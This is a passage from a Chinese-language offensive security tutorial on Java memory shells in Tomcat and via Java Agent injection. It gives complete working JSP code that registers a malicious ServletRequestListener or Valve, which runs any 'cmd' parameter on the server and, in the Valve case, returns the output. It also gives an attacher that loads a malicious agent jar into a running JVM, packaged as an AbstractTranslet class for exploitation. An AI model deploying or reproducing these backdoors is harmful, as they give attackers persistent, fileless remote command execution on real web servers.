写内存马主要涉及的是**ServletRequestListener**(由于其在每次请求中都会触发)，而它会触发`StandardContext#listenerStart`，首先用`findApplicationListeners`获取到listener之后进行实例化：

![](./images/213.webp)

然后会根据listener的不同放入不同的数组，我们的目标被放入了eventListeners

![](./images/214.webp)

然后会用`getApplicationEventListeners`获取已注册的应用级事件监听器数组，然后重新设置一次`applicationEventListenersList`，也就是在`applicationEventListenersList`的基础上加上实例化的`eventListeners`：

![](./images/215.webp)

而`getApplicationEventListeners`，顾名思义，就是返回`applicationEventListenersList`的值

![](./images/216.webp)

最后的触发点在`fireRequestInitEvent`，利用`getApplicationEventListeners`获取所有`applicationEventListenersList`进行初始化：

![](./images/217.webp)

分析上述流程我们知道，我们只需要向`applicationEventListenersList`中加入我们的恶意Listener即可，好消息是`StandardContext`里有现成的`addApplicationEventListener`方法用来添加Listener：

![](./images/218.webp)

所以写内存马的思路就很简单了：写Listener、获取`StandardContext`，最后用`addApplicationEventListener`添加Listerner，具体代码如下：

```
<%@ page contentType="text/html;charset=UTF-8" language="java" %>
<%@ page import="org.apache.catalina.core.ApplicationContext" %>
<%@ page import="org.apache.catalina.core.StandardContext" %>
<%@ page import="javax.servlet.*" %>
<%@ page import="java.io.IOException" %>
<%@ page import="java.lang.reflect.Field" %>

<%
    class ListenerDemo implements ServletRequestListener{
        @Override
        public void requestDestroyed(ServletRequestEvent servletServletRequestListenerRequestEvent) {

        }
        @Override
        public void requestInitialized(ServletRequestEvent servletRequestEvent) {
            String cmd = servletRequestEvent.getServletRequest().getParameter("cmd");
            if(cmd != null){
                try {
                    Runtime.getRuntime().exec(cmd);
                } catch (IOException e) {}
            }
        }
    }
%>

<%
    // 获取StandardContext
    ServletContext servletContext =  request.getServletContext();
    Field appctx = servletContext.getClass().getDeclaredField("context");
    appctx.setAccessible(true);
    ApplicationContext applicationContext = (ApplicationContext) appctx.get(servletContext);
    Field stdctx = applicationContext.getClass().getDeclaredField("context");
    stdctx.setAccessible(true);
    StandardContext standardContext = (StandardContext) stdctx.get(applicationContext);

    //实例化一个恶意Listener
    ListenerDemo servletRequestListener = new ListenerDemo();

    //添加Listener
    standardContext.addApplicationEventListener(servletRequestListener);
    out.println("inject success");
%>
```

我们只需要访问一下这个ListenerShell.jsp注册一下我们的恶意Listener，接下来我们就可以在任意位置执行恶意命令，非常灵活：

![](./images/219.webp)

## Valve型内存马

> Tomcat 在处理一个请求调用逻辑时，是如何处理和传递 Request 和 Respone 对象的呢？为了整体架构的每个组件的可伸缩性和可扩展性，Tomcat 使用了职责链模式来实现客户端请求的处理。在 Tomcat 中定义了两个接口：Pipeline（管道）和 Valve（阀）。这两个接口名字很好的诠释了处理模式：数据流就像是流经管道的水一样，经过管道上个一个个阀门。
>
> Pipeline 中会有一个最基础的 Valve（basic），它始终位于末端（最后执行），封装了具体的请求处理和输出响应的过程。Pipeline 提供了 addValve 方法，可以添加新 Valve 在 basic 之前，并按照添加顺序执行。

![](./images/220.webp)

> Tomcat 每个层级的容器（Engine、Host、Context、Wrapper），都有基础的 Valve 实现（StandardEngineValve、StandardHostValve、StandardContextValve、StandardWrapperValve），他们同时维护了一个 Pipeline 实例（StandardPipeline），也就是说，我们可以在任何层级的容器上针对请求处理进行扩展。这四个 Valve 的基础实现都继承了 ValveBase。这个类帮我们实现了生命接口及MBean 接口，使我们只需专注阀门的逻辑处理即可。

因此我们可以知道，Tomcat 中的 **Valve** 是其核心架构的一部分，属于 **Catalina 容器**中的一个重要扩展点，用于**对请求和响应进行拦截、处理、监控或修改**。它是实现类似 **Filter（过滤器）** 的功能，但是在 **Tomcat 内部的更底层、更靠近容器核心的机制**，一般用于日志记录、安全控制、URL 重写、请求拦截等任务。

比如上面提到的StandardEngineValve，可以看到它继承了ValveBase，且我们能拿到输入和输出：

![](./images/221.webp)

那么如何注入Valve呢，我们的老朋友`StandardContext`里其实直接就有，在`StandardContext`里可以看到它使用了很多次 `this.getPipeline`来获取`StandardPipeline`，而这个方法实际上是直接从父类`ContainerBase`继承来的：

![](./images/222.webp)

有了`StandardPipeline`，我们就可以使用`addValve`添加Valve了：

![](./images/223.webp)

最后完整的代码如下：

```
<%@ page contentType="text/html;charset=UTF-8" language="java" %>
<%@ page import="org.apache.catalina.core.ApplicationContext" %>
<%@ page import="org.apache.catalina.core.StandardContext" %>
<%@ page import="javax.servlet.*" %>
<%@ page import="java.io.IOException" %>
<%@ page import="java.lang.reflect.Field" %>
<%@ page import="org.apache.catalina.connector.Request" %>
<%@ page import="org.apache.catalina.valves.ValveBase" %>
<%@ page import="org.apache.catalina.connector.Response" %>

<%
    class ValveDemo extends ValveBase {

        @Override
        public void invoke(Request request, Response response) throws IOException {
            String cmd = request.getParameter("cmd");
            if (cmd != null) {
                Process process = Runtime.getRuntime().exec(cmd);
                java.io.BufferedReader bufferedReader = new java.io.BufferedReader(
                        new java.io.InputStreamReader(process.getInputStream()));
                StringBuilder stringBuilder = new StringBuilder();
                String line;
                while ((line = bufferedReader.readLine()) != null) {
                    stringBuilder.append(line + '\n');
                }
                response.getOutputStream().write(stringBuilder.toString().getBytes());
                response.getOutputStream().flush();
                response.getOutputStream().close();
                return;
            }
        }
    }
%>

<%
    // 获取StandardContext
    ServletContext servletContext =  request.getSession().getServletContext();
    Field appctx = servletContext.getClass().getDeclaredField("context");
    appctx.setAccessible(true);
    ApplicationContext applicationContext = (ApplicationContext) appctx.get(servletContext);
    Field stdctx = applicationContext.getClass().getDeclaredField("context");
    stdctx.setAccessible(true);
    StandardContext standardContext = (StandardContext) stdctx.get(applicationContext);

    //注入恶意Valve
    standardContext.getPipeline().addValve(new ValveDemo());

    out.println("inject success");
%>
```

最后访问一次这个ValveShell.jsp注入一下Valve，最后即可在任意页面RCE，机制类似于Filter：

![](./images/224.webp)

## Agent型内存马

Java Agent 是 Java 提供的一种 **运行时字节码插桩机制**，允许在应用程序启动之前（Premain）或运行时（Attach）动态修改类的行为。通过 `Instrumentation` 接口，Java Agent 可以：

- 修改字节码
- 注入方法逻辑
- 监控敏感 API
- 实现无文件落地的内存后门（如内存马）

Java Agent 常被用于 **性能监控（如 SkyWalking、Arthas）**，但也被攻击者利用，注入恶意逻辑，实现绕过 Filter、Servlet 的隐藏通信通道。

Java Agent 其实只是一个 Java 类而已，但普通的 Java 类以 main 函数作为入口点的，Java Agent 的入口点则是 premain 和 agentmain，所以Java Agent 支持两种方式进行加载：

- 实现 premain 方法，在启动时进行加载 （该特性在 jdk 1.5 之后才有）
- 实现 agentmain 方法，在启动后进行加载 （该特性在 jdk 1.6 之后才有）

### premain

PreDemo.java：

```
import java.lang.instrument.Instrumentation;

public class PreDemo {
    public static void premain(String args, Instrumentation inst){
        for (int i = 0; i < 10; i++) {
            System.out.println("hello I'm premain agent!!!");
        }
    }
}
```

agent.mf（注意最后有个换行）：

```
Manifest-Version: 1.0
Premain-Class: PreDemo
```

接着打包jar：

```
javac PreDemo.java
jar cvfm agent.jar agent.mf PreDemo.class
```

最后应该可以看到一个agent.jar，然后随便写个小demo用Agent.jar进行劫持，按相似流程处理：

```
public class Hello {
    public static void main(String[] args) {
        System.out.println("Hello,Java");
    }
}
```

Hello.mf：

```
Manifest-Version: 1.0
Main-Class: Hello
```

```
javac Hello.java
jar cvfm hello.jar Hello.mf Hello.class
```

接着运行命令如下：

```
java -javaagent:agent.jar -jar hello.jar
```

可以看到现在就在运行 main 方法之前会先去调用我们 jar 包中 Premain-Class：

![](./images/225.webp)

其实最原始的启动命令应该是：

```
java -javaagent:agent.jar[=options] -jar hello.jar
```

这个options是来给我们的premain传参的，也就是这个args，虽然我们的demo里没用上，而这个Instrumentation就大有来头了：

> Instrumentation Instrumentation 是 JVMTIAgent（JVM Tool Interface Agent）的一部分，Java agent 通过这个类和目标 JVM 进行交互，从而达到修改数据的效果 在 Instrumentation 中增加了名叫 transformer 的 Class 文件转换器，转换器可以改变二进制流的数据 Transformer 可以对未加载的类进行拦截，同时可对已加载的类进行重新拦截，所以根据这个特性我们能够实现动态修改字节码

![](./images/226.webp)

其中有一些比较重要的方法：

```
public interface Instrumentation {

    // 增加一个 Class 文件的转换器，转换器用于改变 Class 二进制流的数据，参数 canRetransform 设置是否允许重新转换。在类加载之前，重新定义 Class 文件，ClassDefinition 表示对一个类新的定义，如果在类加载之后，需要使用 retransformClasses 方法重新定义。addTransformer 方法配置之后，后续的类加载都会被 Transformer 拦截。对于已经加载过的类，可以执行 retransformClasses 来重新触发这个 Transformer 的拦截。类加载的字节码被修改后，除非再次被 retransform，否则不会恢复。
    void addTransformer(ClassFileTransformer transformer);

    // 删除一个类转换器
    boolean removeTransformer(ClassFileTransformer transformer);

    // 在类加载之后，重新定义 Class。这个很重要，该方法是 1.6 之后加入的，事实上，该方法是 update 了一个类。
    void retransformClasses(Class<?>... classes) throws UnmodifiableClassException;

    // 判断目标类是否能够修改。
    boolean isModifiableClass(Class<?> theClass);

    // 获取目标已经加载的类。
    @SuppressWarnings("rawtypes")
    Class[] getAllLoadedClasses();

    ......
}
```

我们看到这个addTransformer：

![](./images/227.webp)

他需要一个ClassFileTransformer，而这个东西本质就是一个transform：

![](./images/228.webp)

所以我们只需要向这个transform里写一些恶意代码，就可以在类加载之前被提前调用。

### agentmain

agentmain通过`VirtualMachineDescriptor`和`VirtualMachine`实现加载，通过 VirtualMachine 类的 attach (pid) 方法，可以 attach 到一个运行中的 java 进程上，之后便可以通过 loadAgent (agentJarPath) 来将 agent 的 jar 包注入到对应的进程，然后对应的进程会调用 agentmain 方法。

agent2.mf：

```
Manifest-Version: 1.0
Can-Redefine-Classes: true
Can-Retransform-Classes: true
Agent-Class: AgentDemo
```

然后写一个AgentDemo，按之前的办法打包成jar：

```
import java.lang.instrument.Instrumentation;

public class AgentDemo {
    public static void agentmain(String agentArgs, Instrumentation inst) {
        for (int i = 0; i < 10; i++) {
            System.out.println("hello I'm agentMain!!!");
        }
    }
}
```

接着先把之前的Hello.java改一改，让他一直挂在后台

```
public class Hello {
    public static void main(String[] args) {
        System.out.println("Hello, Java");
        try {
            // 挂起主线程，模拟后台服务
            Thread.currentThread().join();
        } catch (InterruptedException e) {
            e.printStackTrace();
        }
    }
}
```

打包后之后用java -jar运行在后台，用`jps -l`拿到进程号：

![](./images/229.webp)

最后我们写一个attacher：

```
import com.sun.tools.attach.AgentInitializationException;
import com.sun.tools.attach.AgentLoadException;
import com.sun.tools.attach.AttachNotSupportedException;
import com.sun.tools.attach.VirtualMachine;

import java.io.IOException;

public class AgentMain {
    public static void main(String[] args) throws IOException, AttachNotSupportedException, AgentLoadException, AgentInitializationException {
        //目标应用程序的进程号
        String id = "43884";
        //agent的绝对地址
        String jarName = "D:\\java笔记\\Agent\\out\\artifacts\\Agent_jar\\agent2.jar";
        VirtualMachine virtualMachine = VirtualMachine.attach(id);
        virtualMachine.loadAgent(jarName);
        virtualMachine.detach();
    }
}
```

成功注入：

![](./images/230.webp)

### 实战中的使用

当然，用脑子想想也知道实战中premain不大可能用的上，主要还是用agentmain，主要就是要执行恶意的attacher：

```
import com.sun.org.apache.xalan.internal.xsltc.runtime.AbstractTranslet;

public class TestAgentMain extends AbstractTranslet  {
    public TestAgentMain() throws Exception {
        try {
            java.lang.String path = "/home/bmth/web/spring-agent.jar";
            java.io.File toolsPath = new java.io.File(System.getProperty("java.home").replace("jre","lib") + java.io.File.separator + "tools.jar");
            java.net.URL url = toolsPath.toURI().toURL();
            java.net.URLClassLoader classLoader = new java.net.URLClassLoader(new java.net.URL[]{url});
            Class MyVirtualMachine = classLoader.loadClass("com.sun.tools.attach.VirtualMachine");
            Class MyVirtualMachineDescriptor = classLoader.loadClass("com.sun.tools.attach.VirtualMachineDescriptor");
            java.lang.reflect.Method listMethod = MyVirtualMachine.getDeclaredMethod("list", null);
            java.util.List list = (java.util.List) listMethod.invoke(MyVirtualMachine, null);

            System.out.println("Running JVM list ...");
            for (int i = 0; i < list.size(); i++) {
                Object o = list.get(i);
                java.lang.reflect.Method displayName = MyVirtualMachineDescriptor.getDeclaredMethod("displayName", null);
                java.lang.String name = (java.lang.String) displayName.invoke(o, null);
                // 列出当前有哪些 JVM 进程在运行
                // 这里的 if 条件根据实际情况进行更改
                if (name.contains("ezjaba.jar")) {
                    // 获取对应进程的 pid 号
                    java.lang.reflect.Method getId = MyVirtualMachineDescriptor.getDeclaredMethod("id", null);
                    java.lang.String id = (java.lang.String) getId.invoke(o, null);
                    System.out.println("id >>> " + id);
                    java.lang.reflect.Method attach = MyVirtualMachine.getDeclaredMethod("attach", new Class[]{java.lang.String.class});
                    java.lang.Object vm = attach.invoke(o, new Object[]{id});
                    java.lang.reflect.Method loadAgent = MyVirtualMachine.getDeclaredMethod("loadAgent", new Class[]{java.lang.String.class});
                    loadAgent.invoke(vm, new Object[]{path});
                    java.lang.reflect.Method detach = MyVirtualMachine.getDeclaredMethod("detach", null);
                    detach.invoke(vm, null);
                    System.out.println("Agent.jar Inject Success !!");
                    break;
                }
            }
        } catch (Exception e) {
            e.printStackTrace();
        }
    }
    @Override
    public void transform(com.sun.org.apache.xalan.internal.xsltc.DOM document, com.sun.org.apache.xml.internal.serializer.SerializationHandler[] handlers) throws com.sun.org.apache.xalan.internal.xsltc.TransletException {
    }
    @Override
    public void transform(com.sun.org.apache.xalan.internal.xsltc.DOM document, com.sun.org.apache.xml.internal.dtm.DTMAxisIterator iterator, com.sun.org.apache.xml.internal.serializer.SerializationHandler handler) throws com.sun.org.apache.xalan.internal.xsltc.TransletException {

    }
}
```

当然，这里就会有一个问题，我们需要先把恶意的jar传上去，然后才能注入马，可以参考其他师傅搞好的：<https://github.com/KpLi0rn/AgentMemShell>
